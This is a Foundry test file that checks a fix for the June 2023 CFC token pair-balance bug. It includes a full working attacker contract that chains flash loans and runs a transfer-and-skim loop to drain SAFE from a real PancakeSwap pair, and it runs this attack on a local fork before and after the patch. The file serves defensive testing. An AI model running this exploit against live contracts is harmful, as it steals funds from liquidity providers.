// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the CFC (June 2023) pair-balance burn.
//
// The fix (patch/fix.diff): sync() no longer does `_tOwned[uniswapV2Pair] -= sellAmount`
// and `pair.sync()` on a sell. The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/CFC.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-06-CFC_exp --match-path test/CFC_patch.sol -vv

interface IERC20Mini {
    function balanceOf(address) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function decimals() external view returns (uint8);
}

interface IDPPOracleMini {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IPancakeRouterMini {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
    function getAmountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) external view returns (uint256);
    function quote(uint256 amountA, uint256 reserveA, uint256 reserveB) external pure returns (uint256 amountB);
}

interface IPancakePairMini {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function skim(address to) external;
    function mint(address to) external returns (uint256 liquidity);
}

/// The DeFiHackLabs attack from test/CFC_exp.sol, moved into its own contract so it
/// can run against both the original and the etched runtime.
contract CFCAttacker {
    IERC20Mini constant BEP20USDT = IERC20Mini(0x55d398326f99059fF775485246999027B3197955);
    IERC20Mini constant SAFE = IERC20Mini(0x4d7Fa587Ec8e50bd0E9cD837cb4DA796f47218a1);
    IERC20Mini constant CFC = IERC20Mini(0xdd9B223AEC6ea56567A62f21Ff89585ff125632c);
    IDPPOracleMini constant DPPOracle1 = IDPPOracleMini(0xFeAFe253802b77456B4627F8c2306a9CeBb5d681);
    IDPPOracleMini constant DPPOracle2 = IDPPOracleMini(0x9ad32e3054268B849b84a8dBcC7c8f7c52E4e69A);
    IDPPOracleMini constant DPPOracle3 = IDPPOracleMini(0x26d0c625e5F5D6de034495fbDe1F6e9377185618);
    IDPPOracleMini constant DPP = IDPPOracleMini(0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476);
    IDPPOracleMini constant DPPAdvanced = IDPPOracleMini(0x81917eb96b397dFb1C6000d28A5bc08c0f05fC1d);
    IPancakeRouterMini constant Router = IPancakeRouterMini(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));
    IPancakePairMini constant CakeLP = IPancakePairMini(payable(0x595488F902C4d9Ec7236031a1D96cf63b0405CF0));

    function run() external {
        takeFlashloan(DPPOracle1);
    }

    function DPPFlashLoanCall(address, uint256, uint256 quoteAmount, bytes calldata) external {
        if (msg.sender == address(DPPOracle1)) {
            takeFlashloan(DPPOracle2);
        } else if (msg.sender == address(DPPOracle2)) {
            takeFlashloan(DPPOracle3);
        } else if (msg.sender == address(DPPOracle3)) {
            takeFlashloan(DPP);
        } else if (msg.sender == address(DPP)) {
            takeFlashloan(DPPAdvanced);
        } else {
            BEP20USDT.approve(address(Router), type(uint256).max);
            CFC.approve(address(Router), type(uint256).max);
            SAFE.approve(address(Router), type(uint256).max);

            address[] memory path = new address[](2);
            path[0] = address(BEP20USDT);
            path[1] = address(SAFE);
            Router.swapExactTokensForTokens(13_000 * 1e18, 0, path, address(this), block.timestamp + 100);

            (uint256 reserveSAFE, uint256 reserveCFC,) = CakeLP.getReserves();
            uint256 amountOut = Router.getAmountOut(SAFE.balanceOf(address(this)), reserveSAFE, reserveCFC);
            CakeLP.swap(1, (amountOut - (amountOut / 250)) - 1, address(this), hex"307831323334");

            CFC.transfer(address(CakeLP), CFC.balanceOf(address(this)));
            CakeLP.skim(address(this));

            for (uint256 i; i < 18; ++i) {
                CFC.transfer(address(CakeLP), CFC.balanceOf(address(CakeLP)) - 1);
                CakeLP.skim(address(this));
            }

            path[0] = address(CFC);
            path[1] = address(SAFE);
            Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                CFC.balanceOf(address(this)) / 40, 0, path, address(this), block.timestamp + 100
            );

            (reserveSAFE, reserveCFC,) = CakeLP.getReserves();
            uint256 transferAmountSAFE = Router.quote(CFC.balanceOf(address(this)), reserveCFC, reserveSAFE);
            SAFE.transfer(address(CakeLP), transferAmountSAFE);
            CFC.transfer(address(CakeLP), CFC.balanceOf(address(this)));
            CakeLP.mint(address(this));

            path[0] = address(SAFE);
            path[1] = address(BEP20USDT);
            Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                SAFE.balanceOf(address(this)), 0, path, address(this), block.timestamp + 100
            );
        }
        BEP20USDT.transfer(msg.sender, quoteAmount);
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        SAFE.transfer(address(CakeLP), SAFE.balanceOf(address(this)));
    }

    function takeFlashloan(IDPPOracleMini oracle) internal {
        oracle.flashLoan(0, BEP20USDT.balanceOf(address(oracle)), address(this), new bytes(1));
    }
}

contract CFCPatchTest is Test {
    IERC20Mini constant BEP20USDT = IERC20Mini(0x55d398326f99059fF775485246999027B3197955);
    IERC20Mini constant SAFE = IERC20Mini(0x4d7Fa587Ec8e50bd0E9cD837cb4DA796f47218a1);
    IERC20Mini constant CFC = IERC20Mini(0xdd9B223AEC6ea56567A62f21Ff89585ff125632c);
    IPancakeRouterMini constant Router = IPancakeRouterMini(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));
    IPancakePairMini constant CakeLP = IPancakePairMini(payable(0x595488F902C4d9Ec7236031a1D96cf63b0405CF0));

    // 6,124.398799521459371489 BEP20USDT, the profit logged by test/CFC_exp.sol.
    uint256 constant VULNERABLE_PROFIT = 6124398799521459371489;
    string constant PATCHED_RUNTIME = "patch/runtime/0xdd9b223aec6ea56567a62f21ff89585ff125632c.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 29_116_478);
        vm.label(address(CFC), "CFC");
        vm.label(address(CakeLP), "CakeLP");
        vm.label(address(SAFE), "SAFE");
        vm.label(address(BEP20USDT), "BEP20USDT");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(CFC), code);
    }

    function _reserves() internal view returns (uint256 reserveSAFE, uint256 reserveCFC) {
        (reserveSAFE, reserveCFC,) = CakeLP.getReserves();
    }

    /// Control: the unpatched token lets the skim loop drain SAFE out of the pair.
    function test_vulnerable_skimDrainsSafe() public {
        (uint256 safeBefore, uint256 cfcBefore) = _reserves();
        CFCAttacker attacker = new CFCAttacker();
        attacker.run();
        uint256 profit = BEP20USDT.balanceOf(address(attacker));
        (uint256 safeAfter, uint256 cfcAfter) = _reserves();
        emit log_named_decimal_uint("vulnerable: attacker BEP20USDT", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair SAFE before", safeBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair SAFE after", safeAfter, 18);
        emit log_named_decimal_uint("vulnerable: pair CFC before", cfcBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair CFC after", cfcAfter, 18);
        assertEq(profit, VULNERABLE_PROFIT, "vulnerable skim loop should net 6,124.40 USDT");
        assertLt(safeAfter, safeBefore, "pair SAFE reserve must fall");
    }

    /// The same attack against the patched token reverts, and the pair is untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 safeBefore, uint256 cfcBefore) = _reserves();
        uint256 pairCfcBefore = CFC.balanceOf(address(CakeLP));
        CFCAttacker attacker = new CFCAttacker();
        vm.expectRevert(bytes("Insufficient Balance"));
        attacker.run();
        (uint256 safeAfter, uint256 cfcAfter) = _reserves();
        emit log_named_decimal_uint("patched: pair SAFE", safeAfter, 18);
        emit log_named_decimal_uint("patched: pair CFC reserve", cfcAfter, 18);
        emit log_named_decimal_uint("patched: pair CFC balance", CFC.balanceOf(address(CakeLP)), 18);
        assertEq(safeAfter, safeBefore, "SAFE reserve unchanged");
        assertEq(cfcAfter, cfcBefore, "CFC reserve unchanged");
        assertEq(CFC.balanceOf(address(CakeLP)), pairCfcBefore, "pair CFC balance unchanged");
        assertEq(BEP20USDT.balanceOf(address(attacker)), 0, "attacker keeps no USDT");
    }

    /// A wallet transfer is untaxed, and an honest sell adds CFC to the pair instead of burning it.
    function test_patched_honestSellKeepsReserves() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 seed = 2_000 ether;
        deal(address(CFC), alice, seed);

        vm.prank(alice);
        CFC.transfer(bob, 100 ether);
        assertEq(CFC.balanceOf(bob), 100 ether, "wallet transfer is not taxed");
        assertEq(CFC.balanceOf(alice), seed - 100 ether, "sender debited the full amount");

        (uint256 safeBefore, uint256 cfcBefore) = _reserves();
        vm.startPrank(alice);
        CFC.approve(address(Router), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(CFC);
        path[1] = address(SAFE);
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            1_000 ether, 0, path, alice, block.timestamp + 100
        );
        vm.stopPrank();

        uint256 safeGot = SAFE.balanceOf(alice);
        (uint256 safeAfter, uint256 cfcAfter) = _reserves();
        emit log_named_decimal_uint("honest: SAFE received", safeGot, 18);
        emit log_named_decimal_uint("honest: pair SAFE before", safeBefore, 18);
        emit log_named_decimal_uint("honest: pair SAFE after", safeAfter, 18);
        emit log_named_decimal_uint("honest: pair CFC before", cfcBefore, 18);
        emit log_named_decimal_uint("honest: pair CFC after", cfcAfter, 18);
        assertEq(CFC.balanceOf(alice), seed - 100 ether - 1_000 ether, "sell debits the seller");
        assertGt(safeGot, 0, "seller receives SAFE");
        assertGt(cfcAfter, cfcBefore, "pair CFC reserve increases instead of being burned");
        assertLt(safeAfter, safeBefore, "pair pays SAFE for the sell");
        assertGt(safeAfter, safeBefore - 500 ether, "a 1,000 CFC sell must not drain the SAFE reserve");
    }
}
